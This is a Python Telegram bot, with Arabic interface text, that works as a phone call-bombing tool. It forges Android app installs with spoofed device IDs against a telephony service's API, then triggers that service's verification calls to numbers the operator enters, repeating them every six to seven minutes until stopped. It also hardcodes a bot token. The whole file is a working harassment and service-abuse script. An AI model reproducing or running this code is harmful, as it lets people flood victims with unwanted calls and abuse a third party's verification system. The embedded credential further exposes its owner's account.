import json
import random
import string
import threading
import time
import uuid
import requests
import telebot

# ==========================================
# إعدادات البوت والصلاحيات والاستضافة
# ==========================================
BOT_TOKEN = "9146089941:AAEuPkVCXI-QwQvrXE4YgtzAsXRdlmWOCak"
ALLOWED_USER_ID = 7439722601

INSTALL_URL = "https://api.telz.com/app/install"
AUTH_CALL_URL = "https://api.telz.com/app/auth_call"

# مدة تكرار نفس الرقم (بالثواني): 6m00s إلى 6m56s
MIN_REPEAT_SECONDS = 6 * 60
MAX_REPEAT_SECONDS = 6 * 60 + 56
# ==========================================

bot = telebot.TeleBot(BOT_TOKEN, parse_mode=None)

# حالة المحادثة لكل مستخدم
user_sessions = {}

# حالة التشغيل النشطة حالياً
active_run = {
    "running": False,
    "stop_event": threading.Event(),
    "thread": None,
}


def is_authorized(message):
    return message.from_user and message.from_user.id == ALLOWED_USER_ID


def generate_unique_ids():
    timestamp = int(time.time() * 1000)
    random_id = "".join(random.choices(string.ascii_lowercase + string.digits, k=16))
    unique_uuid = str(uuid.uuid4())
    return timestamp, random_id, unique_uuid


def parse_error_message(response):
    try:
        data = response.json()
        if isinstance(data, dict):
            return data.get("status") or data.get("message") or response.text
        return str(data)
    except ValueError:
        return response.text.strip() or f"HTTP {response.status_code}"


def pick_random_repeat_seconds():
    return random.uniform(MIN_REPEAT_SECONDS, MAX_REPEAT_SECONDS)


def build_targets(numbers, step_seconds):
    base_time = time.monotonic()
    gap = max(0.0, float(step_seconds))
    targets = []
    pos_index = 0
    for raw_num in numbers:
        clean_num = str(raw_num).strip()
        if not clean_num:
            continue
        phone = clean_num if clean_num.startswith("+") else f"+2{clean_num}"
        targets.append({
            "index": pos_index + 1,
            "phone": phone,
            "next_run": base_time + (pos_index * gap),
        })
        pos_index += 1
    return targets


def sleep_cancellable(seconds, stop_event, step_chunk=0.25):
    end_time = time.monotonic() + max(0.0, float(seconds))
    while not stop_event.is_set():
        remaining = end_time - time.monotonic()
        if remaining <= 0:
            break
        time.sleep(min(step_chunk, remaining))


def send_step_request(session, url, headers, payload, stop_event):
    if stop_event.is_set():
        return False, "Stopped"
    try:
        response = session.post(url, data=payload, headers=headers, timeout=15)
        if response.ok and "ok" in response.text.lower():
            return True, "OK"
        return False, parse_error_message(response)
    except requests.RequestException as e:
        return False, str(e)


def execute_single_target(session, target, headers, stop_event):
    if stop_event.is_set():
        return None

    ts, android_id, unique_uuid = generate_unique_ids()

    payload_install = json.dumps({
        "android_id": android_id,
        "app_version": "17.5.17",
        "event": "install",
        "google_exists": "yes",
        "os": "android",
        "os_version": "9",
        "play_market": True,
        "ts": ts,
        "uuid": unique_uuid,
    })

    ok_install, msg_install = send_step_request(session, INSTALL_URL, headers, payload_install, stop_event)
    if stop_event.is_set():
        return None

    if not ok_install:
        status_line = f"[Number {target['index']}] Install failed ({target['phone']}): {msg_install}"
    else:
        payload_auth_call = json.dumps({
            "android_id": android_id,
            "app_version": "17.5.17",
            "attempt": "0",
            "event": "auth_call",
            "lang": "ar",
            "os": "android",
            "os_version": "9",
            "phone": target["phone"],
            "ts": ts,
            "uuid": unique_uuid,
        })
        ok_call, msg_call = send_step_request(session, AUTH_CALL_URL, headers, payload_auth_call, stop_event)
        if stop_event.is_set():
            return None

        if ok_call:
            status_line = f"[Number {target['index']}] Done sending call to {target['phone']}"
        else:
            status_line = f"[Number {target['index']}] Failed auth call ({target['phone']}): {msg_call}"

    next_delay = pick_random_repeat_seconds()
    target["next_run"] = time.monotonic() + next_delay
    mins = int(next_delay // 60)
    secs = int(round(next_delay % 60))
    return f"{status_line}\nNext call in {mins}m {secs}s"


def runner_worker(chat_id, numbers, step_gap, stop_event):
    targets = build_targets(numbers, step_gap)
    headers = {
        "User-Agent": "Telz-Android/17.5.17",
        "Content-Type": "application/json",
    }

    try:
        bot.send_message(
            chat_id,
            f"تم بدء التشغيل المستمر:\n"
            f"- عدد الأرقام: {len(targets)}\n"
            f"- المدة بين كل رنة وأخرى: {step_gap:g} ثانية\n"
            f"- تكرار نفس الرقم: 6m00s - 6m56s\n"
            f"لإيقاف التشغيل في أي وقت أرسل: /stop"
        )
    except Exception:
        pass

    session = requests.Session()
    last_dispatch_time = None

    try:
        while not stop_event.is_set():
            now = time.monotonic()
            due_targets = [t for t in targets if t["next_run"] <= now]
            due_targets.sort(key=lambda t: t["index"])

            if due_targets:
                for target in due_targets:
                    if stop_event.is_set():
                        break

                    if last_dispatch_time is not None:
                        elapsed = time.monotonic() - last_dispatch_time
                        remaining_gap = step_gap - elapsed
                        if remaining_gap > 0:
                            sleep_cancellable(remaining_gap, stop_event)
                            if stop_event.is_set():
                                break

                    result_text = execute_single_target(session, target, headers, stop_event)
                    last_dispatch_time = time.monotonic()

                    if result_text and not stop_event.is_set():
                        try:
                            bot.send_message(chat_id, result_text)
                        except Exception:
                            pass
            else:
                sleep_cancellable(2.0, stop_event)
    finally:
        session.close()
        active_run["running"] = False
        try:
            bot.send_message(chat_id, "تم إيقاف التشغيل.")
        except Exception:
            pass


@bot.message_handler(commands=["start"])
def handle_start(message):
    if not is_authorized(message):
        return
    if active_run["running"]:
        bot.reply_to(message, "التشغيل شغال حالياً. أرسل /stop للإيقاف أولاً ثم /start للبدء من جديد.")
        return

    user_sessions[message.from_user.id] = {
        "step": "waiting_count",
        "count": 0,
        "numbers": [],
    }
    bot.reply_to(message, "أهلاً بك. عاوز تبعت لكام رقم؟ اكتب العدد:")


@bot.message_handler(commands=["stop"])
def handle_stop(message):
    if not is_authorized(message):
        return
    user_sessions.pop(message.from_user.id, None)
    if active_run["running"]:
        active_run["stop_event"].set()
        bot.reply_to(message, "جاري إيقاف الحلقة المستمرة...")
    else:
        bot.reply_to(message, "لا يوجد تشغيل نشط حالياً.")


@bot.message_handler(func=lambda m: True)
def handle_flow(message):
    if not is_authorized(message):
        return

    uid = message.from_user.id
    session = user_sessions.get(uid)
    if not session:
        bot.reply_to(message, "أرسل /start لبدء إعداد الأرقام والمدة.")
        return

    text = (message.text or "").strip()
    step = session["step"]

    if step == "waiting_count":
        try:
            count = int(text)
            if count <= 0:
                bot.reply_to(message, "اكتب رقماً أكبر من صفر.")
                return
        except ValueError:
            bot.reply_to(message, "اكتب عدداً صحيحاً مثل: 3")
            return

        session["count"] = count
        session["numbers"] = []
        session["step"] = "waiting_numbers"
        bot.reply_to(message, f"تمام. اكتب الرقم رقم 1 من أصل {count}:")

    elif step == "waiting_numbers":
        if not text:
            bot.reply_to(message, "الرقم لا يمكن أن يكون فارغاً. أعد كتابته:")
            return
        session["numbers"].append(text)
        current_len = len(session["numbers"])
        total_count = session["count"]

        if current_len < total_count:
            bot.reply_to(message, f"تم حفظ الرقم {current_len}. اكتب الرقم رقم {current_len + 1} من أصل {total_count}:")
        else:
            session["step"] = "waiting_gap"
            bot.reply_to(message, "تم حفظ كل الأرقام. اكتب الآن المدة (بالثواني) بين كل رنة وأخرى (مثال: 20):")

    elif step == "waiting_gap":
        try:
            gap = float(text)
            if gap < 0:
                bot.reply_to(message, "المدة لا يمكن أن تكون سالبة.")
                return
        except ValueError:
            bot.reply_to(message, "اكتب رقماً صحيحاً للمدة بالثواني مثل: 20")
            return

        if active_run["running"]:
            active_run["stop_event"].set()
            time.sleep(0.5)

        numbers = list(session["numbers"])
        user_sessions.pop(uid, None)

        stop_event = threading.Event()
        active_run["stop_event"] = stop_event
        active_run["running"] = True

        t = threading.Thread(
            target=runner_worker,
            args=(message.chat.id, numbers, gap, stop_event),
            daemon=True,
        )
        active_run["thread"] = t
        t.start()


if __name__ == "__main__":
    bot.infinity_polling(skip_pending=True, timeout=30)
